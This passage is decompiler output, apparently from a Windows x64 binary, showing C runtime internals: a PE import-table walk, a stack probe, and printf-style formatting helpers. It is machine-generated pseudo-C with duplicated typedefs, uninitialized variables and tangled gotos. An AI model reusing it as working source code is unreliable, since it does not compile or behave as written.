                return (unsigned int)(~*(int *)&v5[3].padding_0[0]) >> 31;
            v5 = &v5[3].padding_0[4];
            if (v5 == (char *)v4 + 40 * v3)
                return 0;
        }
    }
}


typedef struct st_140002580_0 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[2];
    unsigned short field_18;
    char padding_1a[118];
    unsigned int field_90;
} st_140002580_0;

typedef struct st_140002580_1 {
    char padding_0[8];
    unsigned int field_8;
} st_140002580_1;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

unsigned long long sub_140002580(int a0)
{
    st_140002580_0 *v1;  // rcx
    unsigned long v2;  // rax
    unsigned int v3;  // r9d
    st_140002580_1 *v4;  // rdx
    st_140002580_1 *v5;  // rdx
    unsigned long v6;  // r8
    unsigned long v7;  // rax

    if (g_140000000 != 23117)
        return 0;
    v1 = g_14000003c + (char *)&g_140000000;
    if (v1->field_0 != 17744)
    {
        return 0;
    }
    else if (v1->field_18 != 523)
    {
        return 0;
    }
    else
    {
        v2 = v1->field_90;
        if (!(unsigned int)v2)
            return 0;
        v3 = v1->field_6;
        v4 = (char *)v1 + v1->field_14 + 24;
        if (!(unsigned short)v3)
            return 0;
        v5 = v4;
        while (1)
        {
            v6 = *(int *)&v5[1].padding_0[0];
            if (v2 >= v6 && v2 < (unsigned int)v6 + v5->field_8)
            {
                v7 = v2 + (char *)&g_140000000;
                while (1)
                {
                    if (!*(int *)(v7 + 4) && !*(int *)(v7 + 12))
                        return 0;
                    if (a0 <= 0)
                        return *(int *)(v7 + 12) + (char *)&g_140000000;
                    a0 -= 1;
                    v7 += 20;
                }
            }
            v5 = &v5[3].padding_0[4];
            if ((char *)v4 + 40 * v3 == v5)
                return 0;
        }
    }
}


long long sub_140002640(unsigned long a0)
{
    unsigned long long v2;  // rax
    unsigned long long *iter;  // rcx
    unsigned long long i;  // rax
    unsigned long long v0[1025];  // [bp-0x1ff8]

    v0[0x3fe] = a0;
    v0[0x3fd] = v2;
    iter = &v0[0x400];
    if (v2 >= 0x1000)
    {
        do
        {
            iter = (char *)iter - 0x1000;
            *iter = *iter;
            i -= 0x1000;
        } while (i > 0x1000);
    }
    *(long long *)((char *)iter - i) = *(long long *)((char *)iter - i);
    return *&v0[0x3fd];
}


int sub_140002680(unsigned long a0, void* a1, long long a2)
{
    unsigned int v1;  // eax

    sub_1400073d0(a0);
    v1 = sub_140004280(0x6000, a0, 0, a1, a2);
    sub_140007440(a0);
    return v1;
}


typedef struct st_1400026d0_0 {
    unsigned long long field_0;
    unsigned int field_8;
} st_1400026d0_0;

long long sub_1400026d0(int a0, st_1400026d0_0 *a1, int a2, long long a3, unsigned int *a4)
{
    unsigned int v5;  // edx
    unsigned short v6;  // r11w
    int v7;  // edx
    unsigned int v8;  // eax
    long long v9;  // rdx
    unsigned int v10;  // ecx
    unsigned int v0;  // [bp-0x24]
    char v1;  // [bp-0x20]
    unsigned long v2;  // [bp-0x18]
    unsigned int v3;  // [bp-0x10]

    v5 = a1->field_8;
    v6 = v5;
    v2 = a1->field_0;
    v3 = v5;
    if (!(v6 & 0x7fff))
    {
        v7 = v2 >> 32;
        if ((unsigned int)v2 || v7)
        {
            if (v7 < 0)
                goto LABEL_14000270d;
            v8 = 2;
            v9 = 0xffffbfc3;
            goto LABEL_14000271c;
        }
        else
        {
            v8 = 0;
            v9 = 0;
            goto LABEL_14000271c;
        }
    }
    if ((v6 & 0x7fff) != 0x7fff)
    {
LABEL_14000270d:
        v8 = 1;
        v9 = (v6 & 0x7fff) - 16446;
        goto LABEL_14000271c;
    }
    else if ((unsigned int)(v2 >> 32) & 0x7fffffff || (unsigned int)v2)
    {
        v0 = 4;
        v9 = 0;
        v10 = 0;
    }
    else
    {
        v8 = 3;
        v9 = 0;
LABEL_14000271c:
        v0 = v8;
        v10 = v5 & 0x8000;
    }
    *a4 = v10;
    return sub_140004f00("@", v9, &v2, &v0, a0, a2, a3, &v1);
}


typedef struct st_1400027c0_0 {
    struct st_1400027c0_1 *field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} st_1400027c0_0;

typedef struct st_1400027c0_1 {
    char field_0;
} st_1400027c0_1;

void sub_1400027c0(char a0, st_1400027c0_0 *a1)
{
    unsigned short v1;  // dx
    int v2;  // eax

    v1 = a1->field_8;
    if (*(char *)((void*)&v1 + 1) & 64 || (v2 = a1->field_24, a1->field_28 > v2))
    {
        if (!(*(char *)((void*)&v1 + 1) & 32))
        {
            *(char *)&a1->field_0[a1->field_24] = a0;
            v2 = a1->field_24;
        }
        else
        {
            fputc(a0, a1->field_0);
            a1->field_24 = a1->field_24 + 1;
            return;
        }
    }
    a1->field_24 = v2 + 1;
    return;
}


typedef struct st_1400027c0_0 {
    struct st_1400027c0_1 *field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} st_1400027c0_0;

typedef struct st_1400027c0_1 {
    char field_0;
} st_1400027c0_1;

void sub_140002820(unsigned short *a0, int a1, st_1400027c0_0 *a2)
{
    int v4;  // esi
    int v5;  // eax
    char *v14;  // r14
    unsigned short v15;  // dx
    unsigned int v16;  // eax
    unsigned int v17;  // eax
    unsigned int v18;  // eax
    int v6;  // edx
    unsigned int v7;  // esi
    unsigned int v8;  // r13d
    unsigned int v9;  // eax
    unsigned int i;  // eax
    unsigned long long v11;  // rsi
    char *v13;  // r15
    char *v0;  // [bp-0x70]
    char v1;  // [bp-0x60]
    char v2;  // [bp-0x58]

    v4 = a1;
    v0 = &v1;
    sub_140007590(&v2, 0);
    v5 = *(int *)&a2->padding_c[4];
    if (v4 <= v5)
        v6 = v4;
    else
        v6 = v5;
    v7 = (v5 >= 0 ? v6 : v4);
    if (*(int *)&a2->padding_c[0] <= (int)v7)
    {
        *(unsigned int *)&a2->padding_c[0] = 0xffffffff;
        v8 = v7 - 1;
        if ((int)v7 <= 0)
        {
            *(unsigned int *)&a2->padding_c[0] = 0xfffffffe;
            return;
        }
    }
    else
    {
        v9 = *(int *)&a2->padding_c[0] - v7;
        *(unsigned int *)&a2->padding_c[0] = v9;
        if (!(*((char *)&a2->field_8 + 1) & 4))
        {
            *(unsigned int *)&a2->padding_c[0] = v9 - 1;
            do
            {
                sub_1400027c0(32, a2);
                i = *(int *)&a2->padding_c[0];
                *(unsigned int *)&a2->padding_c[0] = i - 1;
            } while (i);
            v8 = v7 - 1;
        }
        else
        {
            v8 = v7 - 1;
            if ((int)v7 <= 0)
            {
                *(unsigned int *)&a2->padding_c[0] = *(int *)&a2->padding_c[0] - 1;
                do
                {
LABEL_140002930:
                    sub_1400027c0(32, a2);
                    v18 = *(int *)&a2->padding_c[0];
                    *(unsigned int *)&a2->padding_c[0] = v18 - 1;
                } while ((int)v18 > 0);
                return;
            }
        }
    }
    v11 = 0;
    do
    {
        v13 = &v2;
        v14 = &(&v2)[sub_140007590(&v2, a0[v11])];
        while (1)
        {
            v15 = a2->field_8;
            v13 += 1;
            if (!(*(char *)((void*)&v15 + 1) & 64) && (v16 = a2->field_24, a2->field_28 <= (int)v16))
            {
LABEL_1400028ca:
                a2->field_24 = v16 + 1;
                if (v13 == v14)
                    break;
            }
            else if (!(*(char *)((void*)&v15 + 1) & 32))
            {
                *(char *)&a2->field_0[a2->field_24] = *(v13 - 1);
                v16 = a2->field_24;
                goto LABEL_1400028ca;
            }
            else
            {
                fputc(*(v13 - 1), a2->field_0);
                a2->field_24 = a2->field_24 + 1;
                if (v13 == v14)
                    break;
            }
        }
        v11 += 1;
    } while ((int)(v8 + 1 - v11) > 0);
    v17 = *(int *)&a2->padding_c[0];
    *(unsigned int *)&a2->padding_c[0] = v17 - 1;
    if ((int)v17 <= 0)
        return;
    goto LABEL_140002930;
}


typedef struct ustruct_1 {
    void* field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} ustruct_1;

void sub_1400029c0(char *a0, unsigned int a1, ustruct_1 *a2)
{
    unsigned int v1;  // eax
    unsigned int v2;  // edi
    unsigned int v11;  // edx
    unsigned int v12;  // edx
    unsigned int v13;  // eax
    char *v3;  // rsi
    unsigned int v4;  // edx
    unsigned int v5;  // edi
    unsigned int v6;  // edx
    unsigned int v7;  // eax
    unsigned short v8;  // ax
    unsigned int i;  // eax
    char *v10;  // rsi

    v1 = *(int *)&a2->padding_c[4];
    v2 = a1;
    v3 = a0;
    if ((int)a1 <= (int)v1)
        v4 = v2;
    else
        v4 = v1;
    v5 = ((int)v1 >= 0 ? v4 : v2);
    if (*(int *)&a2->padding_c[0] <= (int)v5)
    {
        *(unsigned int *)&a2->padding_c[0] = 0xffffffff;
        v6 = v5 - 1;
        if (!v5)
        {
            *(unsigned int *)&a2->padding_c[0] = 0xfffffffe;
            return;
        }
        goto LABEL_140002a04;
    }
    else
    {
        v7 = *(int *)&a2->padding_c[0] - v5;
        *(unsigned int *)&a2->padding_c[0] = v7;
        v8 = a2->field_8;
        if (!(*(char *)((void*)&v8 + 1) & 4))
        {
            *(unsigned int *)&a2->padding_c[0] = v7 - 1;
            do
            {
                sub_1400027c0(32, a2);
                i = *(int *)&a2->padding_c[0];
                *(unsigned int *)&a2->padding_c[0] = i - 1;
            } while (i);
            v6 = v5 - 1;
            if (!v5)
                goto LABEL_140002a61;
LABEL_140002a04:
            v8 = a2->field_8;
        }
        else
        {
            v6 = v5 - 1;
            if (!v5)
            {
                *(unsigned int *)&a2->padding_c[0] = *(int *)&a2->padding_c[0] - 1;
                goto LABEL_140002a71;
            }
        }
        v10 = v3;
        while (1)
        {
            v10 += 1;
            if (*(char *)((void*)&v8 + 1) & 64 || (v11 = a2->field_24, a2->field_28 > (int)v11))
            {
                if (!(*(char *)((void*)&v8 + 1) & 32))
                {
                    *((char *)a2->field_0 + a2->field_24) = *(v10 - 1);
                    v11 = a2->field_24;
                }
                else
                {
                    fputc(*(v10 - 1), a2->field_0);
                    v11 = a2->field_24;
                }
            }
            a2->field_24 = v11 + 1;
            if (v10 == &v3[1 + v6])
                break;
            v8 = a2->field_8;
        }
        while (1)
        {
LABEL_140002a61:
            v13 = *(int *)&a2->padding_c[0];
            *(unsigned int *)&a2->padding_c[0] = v13 - 1;
            if ((int)v13 <= 0)
                break;
            v8 = a2->field_8;
LABEL_140002a71:
            if (*(char *)((void*)&v8 + 1) & 64 || (v12 = a2->field_24, a2->field_28 > (int)v12))
            {
                if (!(*(char *)((void*)&v8 + 1) & 32))
                {
                    *((char *)a2->field_0 + a2->field_24) = 32;
                    v12 = a2->field_24;
                }
                else
                {
                    fputc(32, a2->field_0);
                    v12 = a2->field_24;
                }
            }
            a2->field_24 = v12 + 1;
        }
        return;
    }
}


typedef struct ustruct_2 {
    void* field_0;
    unsigned int field_8;
    unsigned int field_c;
    unsigned int field_10;
    char padding_14[16];
    int field_24;
    int field_28;
} ustruct_2;

void sub_140002b10(void* a0, ustruct_2 *a1)
{
    unsigned long v1;  // rdx

    v1 = a1->field_10;
    if (!a0)
        a0 = "(null)";
    sub_1400029c0(a0, ((int)v1 < 0 ? (unsigned int)strlen(a0) : (int)sub_140007350(a0, v1)), a1);
    return;
}


typedef struct ustruct_2 {
    void* field_0;
    unsigned int field_8;
    unsigned int field_c;
    unsigned int field_10;
    char padding_14[16];
    int field_24;
    int field_28;
} ustruct_2;

void sub_140002b60(unsigned int a0, char *a1, ustruct_2 *a2)
{
    unsigned int v4;  // r10d
    char v5[3];  // al
    char *v6;  // r9
    unsigned long long i;  // rcx
    char v0;  // [bp-0xf]
    char v1[3];  // [bp-0xc]
    char v2[3];  // [bp-0xb]

    v4 = a2->field_8;
    a2->field_10 = 0xffffffff;
    if (!a0)
    {
        v5 = 43;
        if (v4 & 0x100)
            goto LABEL_140002bd5;
        if ((char)v4 & 64)
        {
            v6 = &v2[0];
            v1 = 32;
        }
        else
        {
            v6 = &v1[0];
        }
    }
    else
    {
        v5 = 45;
LABEL_140002bd5:
        v1 = v5;
        v6 = &v2[0];
    }
    i = 0;
    do
    {
        v6[i] = a1[i] & 0xffffffdf | (char)v4 & 32;
        i += 1;
    } while (i != 3);
    sub_1400029c0(v1, -&v0 + v6, a2);
    return;
}


typedef struct ustruct_1 {
    void* field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} ustruct_1;

char * sub_140002c00(unsigned long long a0, unsigned long a1, ustruct_1 *a2)
{
    unsigned int v3;  // r13d
    unsigned int v4;  // r14d
    char *v13;  // r12
    unsigned int v14;  // eax
    unsigned long long v16;  // rdx
    unsigned long long v18;  // rdx
    char *v19;  // rsi
    char *v20;  // rsi
    unsigned int v5;  // edi
    char *iter;  // rsi
    char v22;  // al
    char v23;  // r8b
    int v24;  // edi
    char *node;  // rsi
    int v26;  // edx
    int v27;  // eax
    int v28;  // r15d
    unsigned int v6;  // eax
    unsigned long n;  // rdi
    int v30;  // eax
    char *v31;  // rax
    int v32;  // edx
    int v33;  // r13d
    unsigned long v7;  // rax
    char *iter1;  // rax
    char *n1;  // r15
    int v36;  // r13d
    int i;  // r15d
    char *v38;  // rax
    unsigned long long v8;  // rcx
    char *n2;  // r15
    int v40;  // eax
    char *v41;  // rax
    int v42;  // eax
    char *v43;  // rax
    int v9;  // r15d
    char v11;  // cl
    char v12;  // r9b
    char v0;  // [bp-0x58]
    char *v1;  // [bp-0x50]

    v3 = a0;
    if ((unsigned int)a0 != 111)
    {
        v4 = *(int *)&a2->padding_c[4];
        v5 = a2->field_8;
        if ((int)v4 >= 0)
            v6 = v4;
        else
            v6 = 0;
        v7 = v6 + 18;
        if (v5 & 0x1000)
        {
            v8 = 4;
            goto LABEL_140002c49;
        }
        else
        {
            v9 = *(int *)&a2->padding_c[0];
            v11 = 4;
            v12 = 15;
            v13 = &(&v0)[-1 * sub_140002640(a0)];
            goto LABEL_140002d55;
        }
    }
    v4 = *(int *)&a2->padding_c[4];
    v5 = a2->field_8;
    if ((int)v4 >= 0)
        v14 = v4;
    else
        v14 = 0;
    v7 = v14 + 24;
    if (v5 & 0x1000)
    {
        v8 = 3;
LABEL_140002c49:
        if (*(short *)&a2->padding_c[20])
            v7 += (v7 & 0xffffffff) / 3;
        v9 = *(int *)&a2->padding_c[0];
        v13 = &(&v0)[-1 * sub_140002640(v8)];
        v12 = (v3 != 111) * 8 + 7;
        if (v16)
            goto LABEL_140002d5e;
    }
    else
    {
        v9 = *(int *)&a2->padding_c[0];
        v11 = 3;
        v12 = 7;
        v13 = &(&v0)[-1 * sub_140002640(a0)];
LABEL_140002d55:
        if (v18)
        {
LABEL_140002d5e:
            v1 = v13;
            v19 = v13;
            do
            {
                v20 = v19;
                iter = v20 + 1;
                v22 = v12 & (char)v18;
                v23 = v22 + 48;
                v18 >>= v11 & 63;
                *(iter - 1) = (v23 <= 57 ? v23 : v22 + 55 | (char)v3 & 32);
                v19 = iter;
            } while (v18);
            v13 = v1;
            if (iter != v13)
            {
                if ((int)v4 > 0)
                {
                    v26 = iter - v13;
                    v27 = v4 - v26;
                    if (v27 <= 0)
                    {
                        if (v3 == 111)
                            goto LABEL_140002ff8;
                        if (v26 >= v9)
                            goto LABEL_140003060;
                        v28 = v9 - v26;
                        *(int *)&a2->padding_c[0] = v28;
                    }
                    else
                    {
                        v24 = v27 - 1;
LABEL_140002cc1:
                        n = v24 + 1;
                        node = &iter[n];
                        memset(iter, 48, n);
                        goto LABEL_140002cda;
                    }
                }
                else if (v3 != 111)
                {
                    v30 = iter - v13;
                    if (v30 < v9)
                    {
                        v28 = v9 - v30;
                        *(int *)&a2->padding_c[0] = v28;
                    }
                    else
                    {
LABEL_140003060:
                        *(int *)&a2->padding_c[0] = -0x1;
                        node = iter;
                        goto LABEL_140003067;
                    }
                }
                else
                {
LABEL_140002ff8:
                    if (v5 & 0x800)
                    {
                        *iter = 48;
                        node = v20 + 2;
LABEL_140002cda:
                        if (node != v13)
                            goto LABEL_140002ce3;
                        goto LABEL_140002f83;
                    }
                    v31 = iter - v13;
                    v32 = (unsigned int)v31;
                    if (v9 <= (int)(unsigned int)v31)
                    {
                        *(int *)&a2->padding_c[0] = -0x1;
                        node = iter;
LABEL_140002d05:
                        if (v13 >= node)
                            return v31;
                        v5 = a2->field_8;
                        v33 = -0x2;
                        v28 = -0x1;
                        iter = node;
                        goto LABEL_140002e50;
                    }
LABEL_140002faa:
                    v28 = v9 - v32;
                    *(int *)&a2->padding_c[0] = v28;
                    if (v3 == 111)
                    {
                        if ((int)v4 < 0 && (v5 & 0x600) == 0x200)
                        {
                            n2 = v28;
                            memset(iter, 48, n2);
                            iter1 = iter + n2;
                            goto LABEL_140002fed;
                        }
                        goto LABEL_140002df4;
                    }
                }
                if (!(v5 & 0x800))
                {
                    if ((int)v4 < 0 && (v5 & 0x600) == 0x200)
                        goto LABEL_1400030bb;
                    goto LABEL_140002df4;
                }
                v28 -= 2;
                if (v28 <= 0)
                {
                    *iter = v3;
                    iter1 = iter + 2;
                    iter[1] = 48;
                }
                else if ((int)v4 < 0 && (v5 >> 9 & 3) == 1)
                {
LABEL_1400030bb:
                    n1 = v28;
                    memset(iter, 48, n1);
                    iter1 = iter + n1;
                    if (!(v5 & 0x800))
                    {
LABEL_140002fed:
                        v28 = -0x1;
                    }
                    else
                    {
                        *iter1 = v3;
                        v28 = -0x1;
                        iter1 += 2;
                        *(iter1 - 1) = 48;
                    }
                }
                else
                {
                    *iter = v3;
                    iter += 2;
                    *(iter - 1) = 48;
LABEL_140002df4:
                    v36 = v28 - 1;
                    if (!(v5 & 0x400))
                    {
                        do
                        {
                            i = v36;
                            v38 = (unsigned long long)sub_1400027c0(32, a2);
                            v36 = i - 1;
                        } while ((unsigned int)i >= 1);
                        v33 = -0x2;
                        v28 = v36;
                        if (v13 >= iter)
                            return v38;
                        goto LABEL_140002e4d;
                        return v38;
                    }
                    v33 = v36;
                    if (v13 >= iter)
                        goto LABEL_140002eaa;
                    goto LABEL_140002e50;
                }
LABEL_140003048:
                if (v13 >= iter1)
                    return iter1;
                v5 = a2->field_8;
                v33 = v28 - 1;
                iter = iter1;
                while (1)
                {
LABEL_140002e50:
                    iter -= 1;
                    if (!(v5 & 0x4000) && (v40 = a2->field_24, a2->field_28 <= v40))
                    {
LABEL_140002e42:
                        v41 = v40 + 1;
                        a2->field_24 = (unsigned int)v41;
                        if (v13 >= iter)
                            break;
                        else
                            goto LABEL_140002e4d;
                    }
                    else if (!(v5 & 0x2000))
                    {
                        *((char *)a2->field_0 + a2->field_24) = *iter;
                        v40 = a2->field_24;
                        goto LABEL_140002e42;
                    }
                    else
                    {
                        fputc(*iter, a2->field_0);
                        v41 = a2->field_24 + 1;
                        a2->field_24 = (unsigned int)v41;
                        if (v13 >= iter)
                            break;
LABEL_140002e4d:
                        v5 = a2->field_8;
                    }
                }
                if (v28 <= 0)
                    return v41;
                while (1)
                {
                    v5 = a2->field_8;
                    v36 = v33;
LABEL_140002eaa:
                    if (!(v5 & 0x4000) && (v42 = a2->field_24, a2->field_28 <= v42))
                    {
LABEL_140002e9b:
                        a2->field_24 = v42 + 1;
                        v33 = v36 - 1;
                        if ((unsigned int)v36 < 1)
                            return v42 + 1;
                    }
                    else if (!(v5 & 0x2000))
                    {
                        *((char *)a2->field_0 + a2->field_24) = 32;
                        v42 = a2->field_24;
                        goto LABEL_140002e9b;
                    }
                    else
                    {
                        fputc(32, a2->field_0);
                        v43 = a2->field_24 + 1;
                        a2->field_24 = (unsigned int)v43;
                        v33 = v36 - 1;
                        if ((unsigned int)v36 < 1)
                            return v43;
                    }
                }
            }
        }
    }
    a2->field_8 = v5 & 0xfffff7ff;
    if ((int)v4 > 0)
    {
        v24 = v4 - 1;
        iter = v13;
        goto LABEL_140002cc1;
    }
    else
    {
        node = v13;
LABEL_140002f83:
        if (!v4)
        {
LABEL_140002ce3:
            v31 = node - v13;
            v32 = (unsigned int)v31;
            if ((int)(unsigned int)v31 < v9)
                goto LABEL_140002fa7;
            goto LABEL_140002cf4;
        }
        else
        {
            *node = 48;
            node += 1;
            v31 = node - v13;
            v32 = (unsigned int)v31;
            if ((int)(unsigned int)v31 < v9)
            {
LABEL_140002fa7:
                v5 = a2->field_8;
                iter = node;
                goto LABEL_140002faa;
            }
LABEL_140002cf4:
            *(int *)&a2->padding_c[0] = -0x1;
            if (v3 == 111)
                goto LABEL_140002d05;
            v5 = a2->field_8;
LABEL_140003067:
            iter1 = node;
            v28 = -0x1;
            if (v5 & 0x800)
            {
                *node = v3;
                iter1 = node + 2;
                v28 = -0x1;
                node[1] = 48;
                goto LABEL_140003048;
            }
        }
    }
    goto LABEL_140003048;
}


typedef struct ustruct_1 {
    void* field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} ustruct_1;

void sub_140003120(unsigned int a0, ustruct_1 *a1)
{
    unsigned int v2;  // r14d
    unsigned long v3;  // rdi
    char *v12;  // r13
    unsigned long long v13;  // rdx
    char *ptr;  // r13
    unsigned int v15;  // r8d
    char *v16;  // rax
    char v17;  // al
    unsigned long n;  // r15
    unsigned int v19;  // esi
    unsigned int v20;  // eax
    unsigned int i;  // eax
    unsigned int v4;  // eax
    unsigned int v22;  // eax
    unsigned long n1;  // rsi
    char *v24;  // r13
    char *node;  // rsi
    unsigned int v26;  // eax
    unsigned int v27;  // eax
    unsigned int v28;  // eax
    unsigned short v29;  // cx
    unsigned int v30;  // edx
    unsigned long v5;  // rax
    unsigned int v6;  // esi
    char *v8;  // r12
    unsigned long long v9;  // rcx
    unsigned long long v10;  // rcx
    char *iter;  // r8
    char v0;  // [bp-0x48]

    v2 = *(int *)&a1->padding_c[4];
    v3 = a1->field_8;
    if ((int)v2 >= 0)
        v4 = v2;
    else
        v4 = 0;
    v5 = v4 + 23;
    if ((unsigned int)v3 & 0x1000 && *(short *)&a1->padding_c[20])
        v5 += (v5 & 0xffffffff) / 3;
    v6 = *(int *)&a1->padding_c[0];
    v8 = &(&v0)[-1 * sub_140002640(a0)];
    if (!((char)v3 & 128))
    {
LABEL_140003193:
        if (!v10)
        {
            v12 = v8;
            v15 = v2;
            v17 = 1;
            ptr = v12;
            if ((int)v2 > 0)
            {
LABEL_14000323a:
                n = v15;
                ptr = &v12[n];
                memset(v12, 48, n);
LABEL_140003250:
                v17 = v8 == ptr;
            }
            if (v2 && v17)
            {
                v16 = ptr;
LABEL_1400033ec:
                *v16 = 48;
                ptr = v16 + 1;
                goto LABEL_140003263;
            }
        }
        goto LABEL_14000319c;
    }
    else if (!(v9 >> 63 & 1))
    {
        *(char *)&v3 = (char)v3 & 127;
        a1->field_8 = v3;
        goto LABEL_140003193;
    }
    else
    {
        v10 = -v9;
LABEL_14000319c:
        iter = v8;
        while (1)
        {
            if (v8 != iter && (unsigned int)v3 & 0x1000 && *(short *)&a1->padding_c[20] && (iter - v8 & 9223372036854775811) == 3)
            {
                *iter = 44;
                iter += 1;
            }
            v12 = iter + 1;
            v13 = v10 / 10;
            *iter = (char)(v10 - (unsigned int)v13 * 10) + 48;
            if (v10 <= 9)
                break;
            v10 = v13;
            iter = v12;
        }
        ptr = v12;
        if ((int)v2 <= 0)
            goto LABEL_140003250;
        v15 = v2 - (v12 - v8);
        if ((int)v15 > 0)
            goto LABEL_14000323a;
        ptr = v12;
        if (v8 == ptr)
        {
            v16 = v8;
            goto LABEL_1400033ec;
        }
    }
LABEL_140003263:
    if ((int)v6 > 0)
    {
        v19 = v6 - (ptr - v8);
        *(unsigned int *)&a1->padding_c[0] = v19;
        if ((int)v19 > 0)
        {
            if (!((unsigned int)v3 & 448))
            {
LABEL_14000328b:
                if (!((unsigned int)v3 & 0x400))
                {
                    v20 = *(int *)&a1->padding_c[0];
                    *(unsigned int *)&a1->padding_c[0] = v20 - 1;
                    if ((int)v20 > 0)
                    {
                        do
                        {
                            sub_1400027c0(32, a1);
                            i = *(int *)&a1->padding_c[0];
                            *(unsigned int *)&a1->padding_c[0] = i - 1;
                        } while ((int)i > 0);
                        v3 = a1->field_8;
                    }
                }
            }
            else
            {
                *(unsigned int *)&a1->padding_c[0] = v19 - 1;
                if ((int)v2 >= 0 || ((unsigned int)v3 & 0x600) != 0x200)
                    goto LABEL_14000328b;
                v22 = *(int *)&a1->padding_c[0];
                *(unsigned int *)&a1->padding_c[0] = v22 - 1;
                if ((int)v22 > 0)
                {
                    n1 = v22;
                    v24 = &ptr[n1];
                    memset(ptr, 48, n1);
                    *(unsigned int *)&a1->padding_c[0] = 0xffffffff;
                    ptr = v24;
                }
            }
        }
    }
    if ((char)v3 & 128)
    {
        *ptr = 45;
        node = ptr + 1;
    }
    else if ((unsigned int)v3 & 0x100)
    {
        *ptr = 43;
        node = ptr + 1;
    }
    else
    {
        node = ptr;
        if ((char)v3 & 64)
        {
            *ptr = 32;
            node += 1;
        }
    }
    if (v8 < node)
    {
        while (1)
        {
            node -= 1;
            if (!((unsigned int)v3 & 0x4000) && (v26 = a1->field_24, a1->field_28 <= (int)v26))
            {
LABEL_1400032ca:
                a1->field_24 = v26 + 1;
                if (v8 == node)
                    break;
                else
                    goto LABEL_1400032d5;
            }
            else if (!((unsigned int)v3 & 0x2000))
            {
                *((char *)a1->field_0 + a1->field_24) = *node;
                v26 = a1->field_24;
                goto LABEL_1400032ca;
            }
            else
            {
                fputc(*node, a1->field_0);
                a1->field_24 = a1->field_24 + 1;
                if (v8 == node)
                    break;
LABEL_1400032d5:
                v3 = a1->field_8;
            }
        }
    }
    v27 = *(int *)&a1->padding_c[0];
    while (1)
    {
        v28 = v27 - 1;
        *(unsigned int *)&a1->padding_c[0] = v28;
        if ((int)v27 <= 0)
            break;
        v29 = a1->field_8;
        if (*(char *)((void*)&v29 + 1) & 64 || (v30 = a1->field_24, a1->field_28 > (int)v30))
        {
            if (!(*(char *)((void*)&v29 + 1) & 32))
            {
                *((char *)a1->field_0 + a1->field_24) = 32;
                v30 = a1->field_24;
                v28 = *(int *)&a1->padding_c[0];
            }
            else
            {
                fputc(32, a1->field_0);
                v30 = a1->field_24;
                v28 = *(int *)&a1->padding_c[0];
            }
        }
        a1->field_24 = v30 + 1;
        v27 = v28;
    }
    return;
}


typedef struct ustruct_1 {
    void* field_0;
    unsigned int field_8;
    char padding_c[24];
    int field_24;
    int field_28;
} ustruct_1;

void sub_1400034d0(ustruct_1 *a0)
{
    unsigned short v4;  // dx
    ustruct_1 *v5;  // rcx
    unsigned int v6;  // eax
    char *v8;  // rsi
    long long v9;  // rdx
    unsigned int v10;  // eax
    char *v11;  // r12
    unsigned short v12;  // dx
    unsigned int v13;  // eax
    char v0;  // [bp-0x38]
    char v1;  // [bp-0x32]
    unsigned long v2;  // [bp-0x30], Other Possible Types: unsigned long long

    if (*(int *)&a0->padding_c[8] != 0xfffffffd)
    {
        v4 = *(short *)&a0->padding_c[12];
        v5 = a0;
    }
    else
    {
        v2 = 0;
        v6 = sub_140007840(&v1, localeconv()->decimal_point, 16, &v2);
        if ((int)v6 > 0)
        {
            v4 = v1;
            *(unsigned short *)&a0->padding_c[12] = v4;
        }
        else
        {
            v4 = *(short *)&a0->padding_c[12];
        }
        *(unsigned int *)&a0->padding_c[8] = v6;
    }
    if (!v4)
    {
        sub_1400027c0(46, a0);
        return;
    }
    v2 = 0;
    v8 = &(&v0)[-1 * sub_140002640(v5)];
    v10 = sub_140007590(v8, v9);
    if ((int)v10 <= 0)
    {
        sub_1400027c0(46, a0);
        return;
    }
    v11 = &v8[v10];
    while (1)
    {
        v12 = a0->field_8;
        v8 += 1;
        if (!(*(char *)((void*)&v12 + 1) & 64) && (v13 = a0->field_24, a0->field_28 <= (int)v13))
        {
LABEL_14000354a:
            a0->field_24 = v13 + 1;
            if (v11 == v8)
                break;
        }
        else if (!(*(char *)((void*)&v12 + 1) & 32))
        {
            *((char *)a0->field_0 + a0->field_24) = *(v8 - 1);
            v13 = a0->field_24;
            goto LABEL_14000354a;
        }
        else
        {
            fputc(*(v8 - 1), a0->field_0);
            a0->field_24 = a0->field_24 + 1;
            if (v11 == v8)
                break;
        }
    }
    return;
}


typedef struct ustruct_3 {
    void* field_0;
    unsigned int field_8;
    char field_c;
    char padding_d[2];
    unsigned int field_f;
    unsigned int field_13;
    char padding_17[1];
    unsigned short field_18;
    char padding_1a[10];
    int field_24;
    int field_28;
} ustruct_3;

void sub_140003620(unsigned int a0, char *a1, int a2, ustruct_3 *a3)
{
    int v1;  // eax
    char *v2;  // rdi
    int v11;  // ecx
    int v12;  // eax
    int v13;  // edx
    int j;  // eax
    int k;  // eax
    char v16;  // cl
    int v18;  // esi
    int v19;  // eax
    int v20;  // esi
    int i;  // esi
    int v21;  // eax
    char v22;  // cl
    int v4;  // edx
    int v5;  // eax
    int v6;  // eax
    unsigned short v7;  // dx
    int l;  // edx
    unsigned int v9;  // r8d
    unsigned int v10;  // edx

    v1 = *(int *)&a3->field_c;
    v2 = a1;
    i = a2;
    if (a2 > 0)
    {
        if (a2 <= v1)
        {
            v4 = *(int *)((char *)&a3->field_f + 1);
            v5 = v1 - a2;
            if (v5 > *(int *)((char *)&a3->field_f + 1))
                goto LABEL_14000365c;
            *(int *)&a3->field_c = -0x1;
            v6 = -0x1;
            if (*((char *)&a3->field_8 + 1) & 16)
                goto LABEL_140003977;
LABEL_140003680:
            if (v6 > 0)
                goto LABEL_140003684;
            goto LABEL_1400036c3;
        }
        else
        {
            *(int *)&a3->field_c = -0x1;
            if (*((char *)&a3->field_8 + 1) & 16 && *(short *)&a3->padding_1a[6])
            {
                v6 = -0x1;
                goto LABEL_140003901;
            }
        }
    }
    if (v1 > 0)
    {
        v4 = *(int *)((char *)&a3->field_f + 1);
        v5 = v1 - 1;
        if (v5 <= *(int *)((char *)&a3->field_f + 1))
            goto LABEL_1400037a7;
LABEL_14000365c:
        v6 = v5 - v4;
